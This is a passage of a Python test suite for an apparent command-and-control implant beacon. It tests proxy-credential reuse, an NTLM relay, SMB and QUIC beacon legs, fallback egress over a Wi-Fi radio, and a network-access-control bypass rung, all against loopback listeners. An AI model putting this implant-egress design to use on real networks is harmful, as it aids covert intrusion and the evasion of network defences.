        with mock.patch.object(beacon_mod._HttpSession, "post", post):
            beacon._https_post("beacon", {"a": 1})

        self.assertEqual(len(bound), 2)
        self.assertEqual(bound[-1], ("192.168.9.42", 0),
                         "the retry left by the dead tapped port")


class TestTheRawPostTheReplayUses(unittest.TestCase):
    """`_HttpSession.post_raw`: the bytes go out as they came in.

    Driven through the session's own opener rather than through a patched
    `post_raw`, because the thing under test here *is* `post_raw`: a
    version that sent an empty body would satisfy every test that stands
    it in for itself.
    """

    def captured(self, status=200):
        session = beacon_mod._HttpSession()
        seen = {}

        class FakeOpener(object):
            def open(self, request, timeout=None):
                seen["request"] = request
                seen["timeout"] = timeout
                if status >= 400:
                    raise beacon_mod.urllib.error.HTTPError(
                        request.full_url, status, "no", {},
                        io.BytesIO(b"refused"))

                class Response(object):
                    @staticmethod
                    def getcode():
                        return status

                    @staticmethod
                    def read():
                        return b"ok"
                return Response()

        session._build_opener = lambda: FakeOpener()
        return session, seen

    def test_the_body_and_the_headers_go_out_unchanged(self):
        session, seen = self.captured()
        response = session.post_raw(
            "http://portal.lan/login", b"user=guest&accept=1",
            {"Content-Type": "application/x-www-form-urlencoded"},
            timeout=20)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(seen["request"].data, b"user=guest&accept=1")
        self.assertEqual(seen["request"].get_method(), "POST")
        self.assertEqual(seen["request"].get_header("Content-type"),
                         "application/x-www-form-urlencoded")
        self.assertEqual(seen["timeout"], 20)

    def test_a_sessions_own_headers_are_carried_on_a_json_post(self):
        # Where the borrowed credential actually goes out. `post` is what
        # every leg of this beacon uses, and a version that dropped
        # `self.headers` would leave the rung silently doing nothing: the
        # proxy would answer 407 again and the operator would read
        # "credential borrowed" in the trail.
        session, seen = self.captured()
        session.headers["Proxy-Authorization"] = "Basic Y29ycDpwdw=="
        session.post("http://127.0.0.1/api", {"a": 1}, {})
        self.assertEqual(seen["request"].get_header("Proxy-authorization"),
                         "Basic Y29ycDpwdw==")

    def test_a_per_request_header_wins_over_the_sessions(self):
        session, seen = self.captured()
        session.headers["X-Thing"] = "session"
        session.post("http://127.0.0.1/api", {"a": 1}, {"X-Thing": "request"})
        self.assertEqual(seen["request"].get_header("X-thing"), "request")

    def test_a_sessions_own_headers_are_carried_on_a_raw_post(self):
        session, seen = self.captured()
        session.headers["Proxy-Authorization"] = "Basic Y29ycDpwdw=="
        session.post_raw("http://portal.lan/login", b"a=1", {})
        self.assertEqual(seen["request"].get_header("Proxy-authorization"),
                         "Basic Y29ycDpwdw==")

    def test_a_refusal_is_an_answer_and_not_an_exception(self):
        session, _ = self.captured(status=403)
        self.assertEqual(session.post_raw("http://portal.lan/login", b"a=1",
                                          {}).status_code, 403)


class TestTheBindIsASocketFactAndNotAField(unittest.TestCase):
    """What the kernel did, read off the far end of a real connection.

    The two handlers under `_HttpSession` are the whole of the radio
    rung's bind: `ip rule from <address>` matches only packets whose
    source *is* that address, so a handler that forwards no
    `source_address` leaves the rung installing a route nothing can
    select -- which is exactly how rung 3 shipped once, and the design's
    recorded lesson from it is that a verb whose effect is on the kernel
    cannot be proved by asserting its argument. Every other test of the
    bind asserts `session.source_address`, a field; these two connect to
    a listener on this host and read the source that listener *observed*.

    Loopback has one address everywhere this suite runs, so the **port**
    carries the discrimination. `source_address` is a pair, the rung
    passes port 0 and lets the kernel choose, and pinning the port here
    is the same mechanism seen from the far end: with the handlers
    dropping it, the connection arrives from an ephemeral port that is
    not this one.
    """

    def a_free_port(self) -> int:
        """A port nothing is listening on, for the client to bind.

        Asked of the kernel rather than picked: a hard-coded port would
        be a test that fails on whichever machine happens to be using it.
        There is a window between this closing the probe and the client
        binding, which `bound_to` handles by asking for another one.
        """
        probe = socket.socket()
        try:
            probe.bind(("127.0.0.1", 0))
            return probe.getsockname()[1]
        finally:
            probe.close()

    def bound_to(self, attempt):
        """Run `attempt(port)` from a pinned local port; return the port.

        Retried on `EADDRINUSE` alone, and three times: something else on
        this machine taking the port between `a_free_port` and the
        connect is the one failure here that is not about the code under
        test, and swallowing any wider class of error would be a test
        that passes when the bind does not work at all.
        """
        last = None
        for _ in range(3):
            port = self.a_free_port()
            try:
                attempt(port)
            except OSError as exc:
                if getattr(exc, "errno", None) != errno.EADDRINUSE:
                    raise
                last = exc
                continue
            except urllib_error.URLError as exc:
                reason = getattr(exc, "reason", None)
                if getattr(reason, "errno", None) != errno.EADDRINUSE:
                    return port
                last = exc
                continue
            return port
        raise AssertionError("no free local port stayed free: %r" % (last,))

    def observed(self, seen):
        """Wait for the listener thread to record its peer, with a deadline.

        The accept happens on another thread, so asserting straight after
        the connect is a race -- the lesson `tunnel/shell.py`'s sidecar
        cost this project once already: wait for the thing, not for the
        call to return.
        """
        deadline = time.time() + 5
        while not seen and time.time() < deadline:
            time.sleep(0.01)
        self.assertTrue(seen, "the listener recorded no connection in 5 s")
        return list(seen)

    def session(self, port):
        session = beacon_mod._HttpSession()
        # No proxy from this machine's environment: `http_proxy` set by
        # whoever is running the suite would send the request somewhere
        # else entirely, and the test would be about their proxy.
        session.trust_env = False
        session.source_address = ("127.0.0.1", port)
        return session

    def test_an_http_request_arrives_from_the_address_it_was_bound_to(self):
        seen = []

        class Handler(BaseHTTPRequestHandler):
            def do_POST(self):
                seen.append(self.client_address)
                body = b"ok"
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *_args):
                pass

        server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        thread = threading.Thread(target=server.serve_forever,
                                  kwargs={"poll_interval": 0.05},
                                  daemon=True)
        thread.start()

        def stop():
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

        self.addCleanup(stop)
        url = "http://127.0.0.1:%d/x" % server.server_address[1]
        answered = []

        def attempt(port):
            del seen[:]
            response = self.session(port).post_raw(url, b"a=1", {}, timeout=10)
            answered.append(response.status_code)

        port = self.bound_to(attempt)
        self.assertEqual(answered, [200])
        self.assertEqual(seen, [("127.0.0.1", port)])

    def test_an_https_request_arrives_from_the_address_it_was_bound_to(self):
        # A plain TCP listener and not a TLS one: the handshake is not the
        # subject and cannot be set up from the standard library, which
        # cannot mint a certificate. The source address is carried by the
        # connection, and the listener has read it off the accepted socket
        # before it declines to speak TLS -- so the request failing is
        # part of the arrangement, and what it failed *with* is checked.
        seen = []
        listener = socket.socket()
        listener.bind(("127.0.0.1", 0))
        listener.listen(2)
        # With a timeout, so the thread below can be asked to stop: closing
        # a listening socket is not guaranteed to wake another thread out
        # of `accept`, and the first draft of this test spent five seconds
        # per run proving it.
        listener.settimeout(0.2)
        done = threading.Event()

        def accept():
            while not done.is_set():
                try:
                    connection, peer = listener.accept()
                except socket.timeout:
                    continue
                except OSError:
                    return
                seen.append(peer)
                connection.close()

        thread = threading.Thread(target=accept, daemon=True)
        thread.start()

        def stop():
            done.set()
            thread.join(timeout=5)
            listener.close()

        self.addCleanup(stop)
        url = "https://127.0.0.1:%d/x" % listener.getsockname()[1]
        refused = []

        def attempt(port):
            del seen[:]
            try:
                self.session(port).post_raw(url, b"a=1", {}, timeout=10)
            except urllib_error.URLError as exc:
                reason = getattr(exc, "reason", None)
                if getattr(reason, "errno", None) == errno.EADDRINUSE:
                    raise
                refused.append(exc)
            else:
                raise AssertionError("the listener spoke TLS after all")

        port = self.bound_to(attempt)
        self.assertEqual(len(refused), 1, refused)
        self.assertEqual(self.observed(seen), [("127.0.0.1", port)])


    def listening(self, kind):
        """A TCP or UDP socket on loopback, and the peers it saw."""
        seen = []
        if kind == "tcp":
            server = socket.socket()
            server.bind(("127.0.0.1", 0))
            server.listen(2)
        else:
            server = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            server.bind(("127.0.0.1", 0))
        server.settimeout(0.2)
        done = threading.Event()

        def serve():
            while not done.is_set():
                try:
                    if kind == "tcp":
                        connection, peer = server.accept()
                        connection.close()
                    else:
                        _data, peer = server.recvfrom(4096)
                except socket.timeout:
                    continue
                except OSError:
                    return
                seen.append(peer)

        thread = threading.Thread(target=serve, daemon=True)
        thread.start()

        def stop():
            done.set()
            thread.join(timeout=5)
            server.close()

        self.addCleanup(stop)
        return seen, "%s:%d" % server.getsockname()

    def a_leg_beacon(self, **legs):
        import base64

        from software.c2.beacon import Beacon, read_way_out_policy
        block = {
            "beacon_interval_seconds": 300, "jitter_percent": 0,
            "encryption_key": base64.b64encode(b"\x24" * 32).decode(),
            "proxy": {"mode": "auto"}, "https": {"enabled": False},
            "dns": {"enabled": False}, "smb": {"enabled": False},
            "quic": {"enabled": False},
            "way_out": read_way_out_policy(None),
        }
        block.update(legs)
        beacon = Beacon({"c2": block})
        beacon._running = False
        self.addCleanup(setattr, beacon, "_running", False)
        return beacon

    def test_the_smb_and_quic_legs_leave_by_it_too(self):
        # `_bound_session` owns the invariant for everything through
        # `_HttpSession`, and `_dns_query` takes a source -- but these two
        # build raw sockets, and they took no bind at all. Two of the four
        # names in `_RESCUE_UPSTREAM`, both advertised in the README and
        # both configured beside gsocket in the shipped yaml: on a build
        # whose primary leg is either of them, rung 3 answered "this
        # implant's own traffic only" and changed nothing about where that
        # leg's packets went. "Every socket this implant opens" was a
        # claim about one class read as a claim about the device.
        #
        # Measured from outside the process: the lease is an address this
        # host does not have, so a socket that really binds it cannot
        # reach a listener on loopback at all -- and a socket that ignores
        # the bind arrives. The listener is the witness, and the
        # unbound run is there so a leg that simply never fires cannot
        # pass this.
        for kind, leg, drive in (
                ("tcp", "smb", lambda beacon: beacon._smb_connect()),
                ("udp", "quic", lambda beacon: beacon._quic_send({"a": 1}))):
            with self.subTest(leg=leg):
                seen, where = self.listening(kind)
                loose = self.a_leg_beacon(**{leg: {"enabled": True,
                                                   "server": where,
                                                   "pipe": "spoolss"}})
                drive(loose)
                self.assertTrue(self.observed(seen),
                                "the %s leg did not reach the listener even "
                                "unbound, so this test proves nothing" % leg)

                bound = self.a_leg_beacon(**{leg: {"enabled": True,
                                                   "server": where,
                                                   "pipe": "spoolss"}})
                bound._way_out_source = "192.0.2.1"
                del seen[:]
                drive(bound)
                time.sleep(0.3)
                self.assertEqual(seen, [],
                                 "the %s leg left by the kernel's own "
                                 "address while the radio rung held a "
                                 "lease" % leg)

    def test_the_ntlm_relays_upstream_hop_leaves_by_it_too(self):
        # On a `proxy.ntlm.enabled` build this is the hop that actually
        # leaves the device: the session the rung binds connects to
        # `127.0.0.1`, which is the relay's own listener. Binding the
        # session alone left rung 3 installing its source rule, reporting
        # "this implant's own traffic only", and sending HTTP out of the
        # dead tapped port -- round two's Critical, on the one proxy
        # configuration nobody had checked.
        seen = []
        listener = socket.socket()
        listener.bind(("127.0.0.1", 0))
        listener.listen(2)
        listener.settimeout(0.2)
        done = threading.Event()

        def accept():
            while not done.is_set():
                try:
                    connection, peer = listener.accept()
                except socket.timeout:
                    continue
                except OSError:
                    return
                seen.append(peer)
                connection.close()

        thread = threading.Thread(target=accept, daemon=True)
        thread.start()

        def stop():
            done.set()
            thread.join(timeout=5)
            listener.close()

        self.addCleanup(stop)
        host, upstream_port = listener.getsockname()
        relay = beacon_mod._NtlmProxyRelay(host, upstream_port,
                                           "CORP\\alice", "s3cret")

        def attempt(port):
            del seen[:]
            relay.source_address = ("127.0.0.1", port)
            relay._connect_upstream().close()

        port = self.bound_to(attempt)
        self.assertEqual(self.observed(seen), [("127.0.0.1", port)])

    def test_a_relay_on_this_host_is_still_the_sessions_proxy(self):
        # The reason to stash the tapped path's proxy is that a proxy on
        # the *host's network* is not reachable from the radio's --
        # and `127.0.0.1` is reachable from every path. On a
        # `proxy.ntlm.enabled` build the session's proxy *is* the local
        # relay's listener, so stashing it meant nothing went through the
        # relay after rung 3: the hop this rung carefully binds had
        # nothing to carry, and two docstrings described a configuration
        # the bind had just destroyed.
        import base64

        from software.c2.beacon import Beacon, read_way_out_policy
        beacon = Beacon({"c2": {
            "beacon_interval_seconds": 300, "jitter_percent": 0,
            "encryption_key": base64.b64encode(b"\x24" * 32).decode(),
            "proxy": {"mode": "auto"}, "https": {"enabled": False},
            "dns": {"enabled": False}, "smb": {"enabled": False},
            "quic": {"enabled": False},
            "way_out": read_way_out_policy(None),
        }})
        beacon._running = False
        self.addCleanup(setattr, beacon, "_running", False)
        beacon._proxy_session = beacon._bound_session()
        beacon._proxy_session.proxies = {
            "http": "http://127.0.0.1:65291",
            "https": "http://127.0.0.1:65291"}

        beacon._way_out_bind("192.168.9.42")

        self.assertEqual(beacon._proxy_session.proxies,
                         {"http": "http://127.0.0.1:65291",
                          "https": "http://127.0.0.1:65291"})
        self.assertEqual(beacon._proxy_session.source_address,
                         ("192.168.9.42", 0))

    def test_a_loopback_relay_proxy_survives_the_second_bind(self):
        # `_egress_radio` ends in a bind on *every* success and its own
        # docstring says a second attempt is the ordinary case -- so a
        # loopback proxy kept by the first bind and dropped by the second
        # meant the relay was reconnected for exactly one cycle, and the
        # upstream hop two rounds of work went into binding carried
        # nothing from the second cycle on.
        import base64

        from software.c2.beacon import Beacon, read_way_out_policy
        beacon = Beacon({"c2": {
            "beacon_interval_seconds": 300, "jitter_percent": 0,
            "encryption_key": base64.b64encode(b"\x24" * 32).decode(),
            "proxy": {"mode": "auto"}, "https": {"enabled": False},
            "dns": {"enabled": False}, "smb": {"enabled": False},
            "quic": {"enabled": False},
            "way_out": read_way_out_policy(None),
        }})
        beacon._running = False
        self.addCleanup(setattr, beacon, "_running", False)
        relay = {"http": "http://127.0.0.1:65291",
                 "https": "http://127.0.0.1:65291"}
        beacon._proxy_session = beacon._bound_session()
        beacon._proxy_session.proxies = dict(relay)

        beacon._way_out_bind("192.168.9.42")
        self.assertEqual(beacon._proxy_session.proxies, relay)
        beacon._way_out_bind("192.168.9.42")

        self.assertEqual(beacon._proxy_session.proxies, relay,
                         "the second bind dropped the relay's own "
                         "listener, so nothing goes through the relay")
        self.assertFalse(beacon._proxy_session.trust_env)

    def test_a_proxy_on_the_hosts_network_is_still_stashed(self):
        import base64

        from software.c2.beacon import Beacon, read_way_out_policy
        beacon = Beacon({"c2": {
            "beacon_interval_seconds": 300, "jitter_percent": 0,
            "encryption_key": base64.b64encode(b"\x24" * 32).decode(),
            "proxy": {"mode": "auto"}, "https": {"enabled": False},
            "dns": {"enabled": False}, "smb": {"enabled": False},
            "quic": {"enabled": False},
            "way_out": read_way_out_policy(None),
        }})
        beacon._running = False
        self.addCleanup(setattr, beacon, "_running", False)
        beacon._proxy_session = beacon._bound_session()
        beacon._proxy_session.proxies = {"http": "http://10.0.0.1:3128"}

        beacon._way_out_bind("192.168.9.42")

        self.assertEqual(beacon._proxy_session.proxies, {})
        self.assertEqual(beacon._way_out_tapped_path[0],
                         {"http": "http://10.0.0.1:3128"})

    def test_the_rung_hands_its_lease_to_a_relay_that_is_already_serving(self):
        # The relay is started by `_init_proxy`, long before any rung
        # runs, so the rung has to reach one that is already serving --
        # which is why the address is a field on it and not a constructor
        # argument.
        import base64

        from software.c2.beacon import Beacon, read_way_out_policy
        beacon = Beacon({"c2": {
            "beacon_interval_seconds": 300, "jitter_percent": 0,
            "encryption_key": base64.b64encode(b"\x24" * 32).decode(),
            "proxy": {"mode": "auto"}, "https": {"enabled": False},
            "dns": {"enabled": False}, "smb": {"enabled": False},
            "quic": {"enabled": False},
            "way_out": read_way_out_policy(None),
        }})
        beacon._running = False
        self.addCleanup(setattr, beacon, "_running", False)
        relay = beacon_mod._NtlmProxyRelay("10.0.0.1", 8080, "a", "b")
        beacon._ntlm_relay = relay

        beacon._way_out_bind("192.168.9.42")
        self.assertEqual(relay.source_address, ("192.168.9.42", 0))
        beacon._way_out_bind("")
        self.assertIsNone(relay.source_address)


class TestWhichRadioTheImplantMayUse(unittest.TestCase):
    """`_radio_iface` against a sysfs tree this test owns.

    The onboard-only rule is a power decision, not a preference: 802.3af
    gives this device about 13 W and it is already bridging and capturing.
    So it is read from the real walk rather than from a stand-in -- a
    stand-in would let a version that happily took a USB adapter pass.
    """

    def tree(self, interfaces):
        root = tempfile.mkdtemp(prefix="raccoon-sysfs-")
        self.addCleanup(shutil.rmtree, root, ignore_errors=True)
        for name, (wireless, bus) in interfaces.items():
            iface = os.path.join(root, name)
            os.makedirs(iface)
            if wireless:
                os.makedirs(os.path.join(iface, "wireless"))
            device = os.path.join(root, "devices", bus, name)
            os.makedirs(device)
            os.symlink(device, os.path.join(iface, "device"))
        patcher = mock.patch.object(beacon_mod, "_SYSFS_NET", root)
        patcher.start()
        self.addCleanup(patcher.stop)

    def beacon(self):
        beacon = beacon_mod.Beacon({"c2": {
            "beacon_interval_seconds": 300, "jitter_percent": 0,
            "encryption_key": __import__("base64").b64encode(
                b"\x24" * 32).decode(),
            "proxy": {"mode": "auto"}, "https": {"enabled": False},
            "dns": {"enabled": False}, "smb": {"enabled": False},
            "quic": {"enabled": False}}})
        self.addCleanup(setattr, beacon, "_running", False)
        return beacon

    def test_an_onboard_radio_is_taken(self):
        self.tree({"eth0": (False, "platform"),
                   "wlan0": (True, "platform/soc/mmc")})
        self.assertEqual(self.beacon()._radio_iface(), ("wlan0", ""))

    def test_a_usb_adapter_is_refused_on_the_power_budget(self):
        self.tree({"eth0": (False, "platform"),
                   "wlan1": (True, "platform/usb/1-1.2")})
        iface, problem = self.beacon()._radio_iface()
        self.assertIsNone(iface)
        self.assertIn("wlan1", problem)
        self.assertIn("USB", problem)
        self.assertIn("13 W", problem)

    def test_an_onboard_radio_wins_over_a_usb_one(self):
        self.tree({"wlan0": (True, "platform/soc/mmc"),
                   "wlan1": (True, "platform/usb/1-1.2")})
        self.assertEqual(self.beacon()._radio_iface()[0], "wlan0")

    def test_a_host_with_no_radio_says_so(self):
        self.tree({"eth0": (False, "platform")})
        iface, problem = self.beacon()._radio_iface()
        self.assertIsNone(iface)
        self.assertIn("no wireless interface", problem)

    def test_an_unreadable_interface_list_is_not_an_exception(self):
        with mock.patch.object(beacon_mod, "_SYSFS_NET",
                               "/proc/no-such-place"):
            iface, problem = self.beacon()._radio_iface()
        self.assertIsNone(iface)
        self.assertTrue(problem)


class TestTheVerbsAndTheDispatchAgree(RungCase):
    def test_every_allowed_verb_is_offered_by_the_unknown_action_arm(self):
        offered = self.beacon()._exec_egress("nonesuch")
        for verb in beacon_mod.EGRESS_VERBS:
            with self.subTest(verb=verb):
                self.assertIn("'egress %s" % verb, offered)

    def test_the_allowed_set_is_the_seven_the_rungs_name(self):
        self.assertEqual(
            beacon_mod.EGRESS_VERBS,
            ("proxy", "rediscover", "gsocket", "credential", "portal",
             "radio", "identity"))


class TestTheFixtureRefusesWhatTheKernelRefuses(RadioCase):
    """The fake `ip route replace` against thirteen measured answers.

    A fixture that models the opposite of the kernel is the root of
    **four** of this branch's Criticals -- its route key was in turn
    metric-blind, tos-blind, type-blind and `local`-blind -- so the one
    arm whose rule is not a lookup table gets its own test, with the
    kernel's answers written down beside it.

    Measured on iproute2 6.1.0, `ip link add d0 type dummy` with
    `10.9.0.2/24`, the install being

        ip route replace default via 10.9.0.1 dev d0 table 100

    against each seeded table below. The rule the answers describe:
    **the kernel resolves the gateway inside table 100, tos 0, and
    refuses iff the longest-prefix match for it is `broadcast`,
    `anycast` or `multicast`.** Nothing shorter reproduces all
    thirteen.
    """

    MEASURED = (
        ([], 0),
        (["broadcast default dev d0 scope link"], 2),
        (["broadcast default dev d0 scope link",
          "10.9.0.0/24 dev d0 scope link"], 0),
        # **Both orders**, because a FIB lookup is a longest-prefix
        # match and not a scan: the kernel answers 0 whichever way `ip
        # route show` happens to print them, and a fake that took the
        # first or the last match would agree with the kernel on one
        # ordering and not the other. The mutation that drops the
        # longest-prefix preference survives with only the first
        # ordering present.
        (["10.9.0.0/24 dev d0 scope link",
          "broadcast default dev d0 scope link"], 0),
        (["broadcast default tos 0x04 dev d0 scope link"], 0),
        (["broadcast default dev d0 scope link metric 50"], 2),
        (["broadcast 10.9.0.0/24 dev d0 scope link"], 2),
        (["broadcast 10.9.0.255 dev d0 scope link"], 0),
        (["multicast 224.0.0.0/4 dev d0 scope link"], 0),
        (["multicast default dev d0 scope link"], 2),
        (["anycast 10.9.0.7 dev d0 scope link"], 0),
        (["anycast default dev d0 scope link"], 2),
        (["blackhole default"], 0),
        (["local default dev lo scope host"], 0),
        # 0, and not 2: an `unreachable` route **covering the
        # gateway** does not stop the install, where a `broadcast` one
        # covering it does. Only the three address types are invalid
        # nexthops; the rejecting types resolve fine and drop traffic
        # later. This row was transcribed as 2 and this test caught it,
        # which is the whole reason it exists.
        (["unreachable 10.9.0.0/24"], 0),
    )

    def test_the_fake_agrees_with_the_kernel_on_every_measured_shape(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)              # installs the fake `_radio_run`
        for seeded, expected in self.MEASURED:
            with self.subTest(seeded=seeded or "(empty)"):
                self.kernel_table_routes[:] = list(seeded)
                self.kernel_table_used = True
                code, output = beacon._radio_run(
                    ["ip", "route", "replace", "table", "100", "default",
                     "via", "10.9.0.1", "dev", "d0"])
                self.assertEqual(
                    code, expected,
                    "the kernel answered %d for this table and the fake "
                    "answered %d (%r)" % (expected, code, output.strip()))


class TestRungFourRecordsBeforeItTearsRungThreeDown(RungCase):
    """The order of the two, because one of them cannot be undone.

    Rung 4's effect is on the tapped port, so the radio rung's lease,
    address, association and client have to go first -- every socket is
    pinned to the radio's address while they are up. But the *record* of
    the request came after that teardown, so a state directory this
    process could not write took rung 3 away **and** failed to ask for
    rung 4: `main.py` never saw a request, the implant had neither way
    out, and the rung was latched spent for the life of the process.

    So the bytes go down first and only an `os.replace` inside one
    directory follows the teardown.
    """

    OPEN = {"flags": [], "ssids": [{"ssid": "GuestWifi", "open": True}]}

    def test_a_request_that_cannot_be_staged_leaves_the_radio_rung_alone(
            self):
        beacon = self.beacon(tap=self.OPEN)
        beacon._way_out_source = "10.9.9.9"
        rolled = []
        beacon._radio_rollback_report = (
            lambda iface, source, why: (rolled.append(source),
                                        ("rolled", True))[1])
        beacon._way_out_stage = lambda name, payload: ""

        answer = beacon._exec_egress("identity")

        self.assertIn("[error]", answer)
        self.assertEqual(rolled, [],
                         "the radio rung was torn down for a request that "
                         "could not be written")
        self.assertFalse(beacon._way_out_identity_spent,
                         "the rung was spent on a disk that may work next "
                         "cycle")

    def test_the_radio_rung_still_goes_first_when_the_request_can_be_made(
            self):
        # The ordering this rung exists with, unchanged: the teardown
        # happens, and it happens before the file is in place.
        import os

        beacon = self.beacon(tap=self.OPEN)
        beacon._way_out_source = "10.9.9.9"
        seen = []
        path = beacon._way_out_path(beacon_mod._WAY_OUT_IDENTITY_NAME)
        beacon._radio_rollback_report = (
            lambda iface, source, why:
            (seen.append(("rollback", os.path.exists(path))),
             ("the radio rung was rolled back", True))[1])

        answer = beacon._exec_egress("identity")

        self.assertNotIn("[error]", answer)
        self.assertEqual(seen, [("rollback", False)],
                         "the request was already in place when the radio "
                         "rung came down, so main.py could have acted on "
                         "it while every socket was still pinned to the "
                         "radio's lease")
        self.assertTrue(os.path.exists(path))

    def test_the_real_staging_failing_leaves_the_radio_rung_alone(self):
        """The same claim, through `_way_out_stage`'s own failure branch.

        Its sibling above stands the method in, so it never reaches the
        `except` that decides what a failed staging *answers*. A
        mutation returning a truthy value from there survived: rung 3
        torn down, rung 4 latched spent, and nothing on the disk for
        `main.py` to act on.

        Driven with a plain file where the state directory belongs,
        which `_way_out_ensure_dir` refuses by name -- the one failure
        this can arrange without a full disk, and it lands in the same
        branch.
        """
        import os

        beacon = self.beacon(tap=self.OPEN)
        beacon._way_out_source = "10.9.9.9"
        rolled = []
        beacon._radio_rollback_report = (
            lambda iface, source, why: (rolled.append(source),
                                        ("rolled", True))[1])
        document = beacon._way_out_document()
        self.assertIsNotNone(document)
        beacon._way_out_document = lambda: document
        shutil.rmtree(self.state, ignore_errors=True)
        with open(self.state, "w") as handle:
            handle.write("not a directory\n")
        self.addCleanup(os.unlink, self.state)

        answer = beacon._exec_egress("identity")

        self.assertIn("[error]", answer)
        self.assertEqual(rolled, [],
                         "the radio rung was torn down although the real "
                         "staging had refused")
        self.assertFalse(beacon._way_out_identity_spent)

    def test_a_state_directory_this_process_cannot_write_declines(self):
        """A guaranteed refusal must not cost an attempt of the budget.

        A read-only `/opt` is how this implant's own image mounts it on
        some of the hardware the page lists, and the rung *is* a request
        file: with nowhere to write it, `main.py` can never see one. The
        refusal sat inside the verb, where `_egress_act` reaches it only
        after spending one of a budget of three.

        **Driven by standing `os.access` in, because the condition
        itself cannot be arranged here.** The first form of this test
        chmodded the state directory to 0500, which fails for a normal
        user and not for **root** -- the user this implant runs as -- so
        it passed on macOS and failed in the Linux container, where the
        suite runs as root. Measured in that container as euid 0:
        `access(W_OK)` on a 0500 directory answers True and a real
        `mkstemp` in it succeeds, so there was nothing to decline; on a
        read-only mount the same call answers **False**, which is the
        cause this check is for and the one a unit test cannot mount.
        The two rarer causes `access` cannot see -- a full disk, a
        directory somebody else owns -- are covered by
        `test_the_real_staging_failing_leaves_the_radio_rung_alone`,
        which drives them through the real write.
        """
        import os

        beacon = self.beacon(tap=self.OPEN)
        self.assertEqual(beacon._egress_nothing_to_work_on("identity"), "")

        real = os.access
        with mock.patch.object(
                beacon_mod.os, "access",
                # **Only `W_OK`**, so that the question asked is pinned
                # too: a stand-in ignoring the mode let a mutation to
                # `os.R_OK` -- a directory this process can *read*,
                # which the shipped one always can -- decline every
                # time and survive.
                lambda path, mode: (False
                                    if (path == beacon._way_out_state_dir
                                        and mode == os.W_OK)
                                    else real(path, mode))):
            why = beacon._egress_nothing_to_work_on("identity")
            self.assertIn("cannot be written", why)
            self.assertIsNone(
                beacon._egress_task("identity"),
                "the rung was offered on a disk it cannot write")

    def test_a_state_directory_that_is_not_there_yet_is_not_a_refusal(self):
        # `access` answers False for a path that does not exist, and the
        # staging **creates** the directory -- so a first boot must not
        # read "not there yet" as "cannot be written". That is what the
        # `isdir` term in front of it is for.
        import os

        beacon = self.beacon(tap=self.OPEN)
        document = beacon._way_out_document()
        self.assertIsNotNone(document)
        beacon._way_out_document = lambda: document
        shutil.rmtree(self.state, ignore_errors=True)
        self.assertFalse(os.path.isdir(self.state))

        self.assertEqual(beacon._egress_nothing_to_work_on("identity"), "")
        self.assertIsNotNone(beacon._egress_task("identity"))


class TestRungFourNamesBothWaysItCanBeSpent(RungCase):
    """The scout publishes one bool for two causes, so the answer says both.

    `scout._identity_spent` is true when the operator set
    `nac_bypass.enabled` -- the identity was taken at boot -- *or* when a
    request was made and taken in an earlier window. Both answers named
    only the first, which sent an operator whose `nac_bypass.enabled` is
    false to the wrong file to find out why their implant refused.
    """

    def _pre_spent_beacon(self):
        beacon = self.beacon()
        handoff.write_document(self.state, {
            "version": handoff.DOCUMENT_VERSION,
            "published": __import__("time").time(),
            "evidence": beacon._egress_state(),
            "tap": {"flags": [], "ssids": []},
            "identity_pre_spent": True,
            "recommendation": None})
        return beacon

    def test_the_verbs_answer_names_both(self):
        answer = self._pre_spent_beacon()._exec_egress("identity")
        self.assertIn("[error]", answer)
        self.assertIn("nac_bypass.enabled", answer)
        self.assertIn("earlier window", answer,
                      "the answer names one of the two causes and reads as "
                      "a claim about this build's configuration")

    def test_the_declines_reason_names_both(self):
        why = self._pre_spent_beacon()._egress_nothing_to_work_on("identity")
        self.assertIn("nac_bypass.enabled", why)
        self.assertIn("earlier window", why)


if __name__ == "__main__":
    unittest.main()
